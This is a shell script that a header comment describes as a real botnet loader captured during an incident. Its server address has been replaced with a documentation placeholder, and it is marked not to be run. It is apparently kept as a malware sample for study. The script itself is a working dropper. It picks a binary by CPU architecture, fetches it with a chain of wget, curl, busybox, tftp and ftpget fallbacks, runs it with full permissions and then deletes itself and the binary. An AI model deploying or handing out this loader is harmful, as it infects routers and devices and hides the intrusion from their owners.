#!/bin/sh
# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.

# Chargeur réel collecté sur gk2 le 07/12/2026 (#4574), adresse du serveur remplacée par 192.0.2.10. NE PAS EXÉCUTER.
export PATH=/usr/sbin:/usr/bin:/sbin:/bin
ARCH=$(uname -m)
case "$ARCH" in
  x86_64|amd64) BIN="x86_64" ;;
  i686|i586|i486|i386) BIN="x86" ;;
  armv7l|armv7*) BIN="armv7-a" ;;
  armv6l|armv6*) BIN="armv6" ;;
  armv5*) BIN="armv5te" ;;
  aarch64|arm64) BIN="aarch64" ;;
  mips64*) BIN="mips" ;;
  mips) BIN="mips" ;;
  mipsel|mipsle) BIN="mipsel" ;;
  powerpc|ppc) BIN="powerpc" ;;
  *) exit 1 ;;
esac
[ "$BIN" = "armv5te" ] && BIN="bot.armv5te"
[ "$BIN" = "armv6" ] && BIN="bot.armv6"
[ "$BIN" = "armv7-a" ] && BIN="bot.armv7-a"
[ "$BIN" = "aarch64" ] && BIN="bot.aarch64"
[ "$BIN" = "mips" ] && BIN="bot.mips"
[ "$BIN" = "mipsel" ] && BIN="bot.mipsel"
[ "$BIN" = "powerpc" ] && BIN="bot.powerpc"
[ "$BIN" = "x86_64" ] && BIN="bot.x86_64"
[ "$BIN" = "x86" ] && BIN="bot.x86"
_SELF="$(cd "$(dirname "$0")" && pwd)/$(basename "$0")"
wget http://192.0.2.10/$BIN -O $BIN 2>/dev/null || curl -s -o $BIN http://192.0.2.10/$BIN 2>/dev/null || /bin/busybox wget http://192.0.2.10/$BIN -O $BIN 2>/dev/null || /bin/busybox wget http://192.0.2.10/$BIN -O - > $BIN 2>/dev/null || tftp 192.0.2.10 -c get $BIN 2>/dev/null || tftp -r $BIN -g 192.0.2.10 2>/dev/null || /bin/busybox tftp -g -l $BIN -r $BIN 192.0.2.10 2>/dev/null || ftpget -v -u anonymous -p anonymous -P 21 192.0.2.10 $BIN $BIN 2>/dev/null || /bin/busybox ftpget -v -u anonymous -p anonymous -P 21 192.0.2.10 $BIN $BIN 2>/dev/null
chmod 777 $BIN; ./$BIN "$@" &
rm -rf $BIN; rm -rf "$_SELF"
